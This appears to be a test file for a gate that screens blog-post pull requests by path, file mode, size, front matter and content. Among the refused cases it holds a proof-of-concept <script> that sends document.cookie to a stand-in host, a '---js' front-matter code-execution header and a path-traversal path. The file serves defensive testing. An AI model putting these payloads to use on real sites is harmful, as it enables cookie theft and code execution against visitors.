import { describe, expect, it } from "bun:test";
import { checkContentChange, MAX_FILES, MAX_FILE_BYTES } from "./check";
import { fakeReader, GOOD_POST, goodPost, type FakeChange } from "./test-support";

const TODAY = "2026-12-09";
const check = (changes: Array<FakeChange & { before?: string }>) => checkContentChange("origin/main", "head-sha", fakeReader(changes), TODAY);
const POST = "content/blog/en/a-post.mdx";
const PROOF_OF_CONCEPT = `---
title: "Tips"
author: "Harry Viennot"
---<script>new Image().src='//x.example/?'+document.cookie</script>: x
---

Normal body.
`;

describe("checkContentChange", () => {
  it.each([
    ["a changed post", [{ path: POST }]],
    ["a new post in each language", ["en", "fr", "es"].map((l) => ({ path: `content/blog/${l}/new-post-2.mdx`, status: "A" }))],
    ["the most files it allows", Array.from({ length: MAX_FILES }, (_, i) => ({ path: `content/blog/en/post-${i}.mdx` }))],
    ["a post of the largest size", [{ path: POST, content: GOOD_POST + "x".repeat(MAX_FILE_BYTES - GOOD_POST.length) }]],
    ["a featured post that stays featured", [{ path: POST, content: goodPost("en", "featured: true\n"), before: goodPost("en", "featured: true\n") }]],
  ])("lets %s through", (_case, changes) => {
    expect(check(changes)).toEqual([]);
  });

  // One row per rule of the change: its status, its mode, and each part of the path.
  it.each([
    ["a deletion", { path: POST, status: "D" }],
    ["a rename", { path: POST, status: "R100" }],
    ["a copy", { path: POST, status: "C100" }],
    ["a type change", { path: POST, status: "T", newMode: "120000" }],
    ["a symlink for a post", { path: POST, status: "A", newMode: "120000" }],
    ["an executable post", { path: POST, newMode: "100755" }],
    ["a file outside the blog", { path: "lib/blog/content-gate/check.ts" }],
    ["a workflow", { path: ".github/workflows/content-gate.yml" }],
    ["a path that climbs out of the blog", { path: "content/blog/../lib/x.mdx" }],
    ["a locale that has no blog", { path: "content/blog/de/a-post.mdx" }],
    ["a folder inside a locale", { path: "content/blog/en/sub/a-post.mdx" }],
    ["a slug with a capital", { path: "content/blog/en/A-Post.mdx" }],
    ["a slug with an underscore", { path: "content/blog/en/a_post.mdx" }],
    ["a slug that starts with a dash", { path: "content/blog/en/-a-post.mdx" }],
    ["a slug with two dashes in a row", { path: "content/blog/en/a--post.mdx" }],
    ["a hidden file", { path: "content/blog/en/.a-post.mdx" }],
    ["a file that is not .mdx", { path: "content/blog/en/a-post.png" }],
    ["a second extension", { path: "content/blog/en/a-post.mdx.js" }],
  ])("refuses %s", (_case, change) => {
    expect(check([change as FakeChange]).length).toBeGreaterThan(0);
  });

  it("refuses an empty pull request, more files than the limit, and a file over the size limit", () => {
    expect(check([])).toEqual(["the pull request changes no file"]);
    expect(check(Array.from({ length: MAX_FILES + 1 }, (_, i) => ({ path: `content/blog/en/post-${i}.mdx` })))).toEqual([
      `the pull request changes ${MAX_FILES + 1} files, the limit is ${MAX_FILES}`,
    ]);
    expect(check([{ path: POST, content: GOOD_POST + "x".repeat(MAX_FILE_BYTES) }])).toEqual([
      expect.stringContaining(`${POST}: ${GOOD_POST.length + MAX_FILE_BYTES} bytes`),
    ]);
  });

  // One row per check inside a post: the header, its schema, the body, the price rule.
  it.each([
    ["a header that names a language", "---js\n(globalThis.__ran = true, {})\n---\n\nBody\n", "front matter"],
    ["a header that is not YAML", "---\ntitle: [unclosed\n---\n\nBody\n", "front matter"],
    ["a header that ends on a ---<script> line", PROOF_OF_CONCEPT, "front matter"],
    ["a header that is only a null", "---\n~\n---\n\nBody\n", "front matter"],
    ["a header with a date that does not exist", GOOD_POST.replace("2026-08-03", "2026-13-45"), "publishedAt"],
    ["a header dated after today", GOOD_POST.replace("2026-12-01", "2026-12-10"), "updatedAt"],
    ["a header with the wrong author", GOOD_POST.replace("Harry Viennot", "Someone Else"), "author"],
    ["a header with a key the blog does not know", goodPost("en", "layout: wide\n"), "layout"],
    ["a featured flag the base does not have", goodPost("en", "featured: true\n"), "featured"],
    ["an iframe", GOOD_POST + '\n<iframe src="https://example.org" />\n', "<iframe>"],
    ["an https image", GOOD_POST + "\n![a](https://example.org/a.png)\n", "image"],
    ["a Stampeo price", GOOD_POST + "\nStampeo starts at €20 a month.\n", "content/blog/en/a-post.mdx:"],
    ["a price in a component attribute", GOOD_POST + '\n<StatBox\n  value="€20"\n  label="a month on Starter"\n/>\n', "content/blog/en/a-post.mdx:"],
  ])("refuses a post with %s", (_case, content, mention) => {
    expect(check([{ path: POST, content, before: GOOD_POST }]).join("\n")).toContain(mention);
  });

  it("refuses an edit that moves the publication date", () => {
    expect(check([{ path: POST, content: GOOD_POST.replace("2026-08-03", "2026-07-01"), before: GOOD_POST }]).join("\n")).toContain("publishedAt");
  });

  it("refuses a post that is not text, and names every problem of every file", () => {
    expect(check([{ path: POST, content: new Uint8Array([0xff, 0xfe, 0x00, 0x41]) }])).toEqual([expect.stringContaining("not valid UTF-8")]);
    expect(
      check([
        { path: "lib/x.ts" },
        { path: POST, content: "---js\n{}\n---\n" },
        { path: "content/blog/fr/un-post.mdx", content: goodPost("fr", "") + "\n<iframe />\n" },
      ])
    ).toHaveLength(3);
  });
});
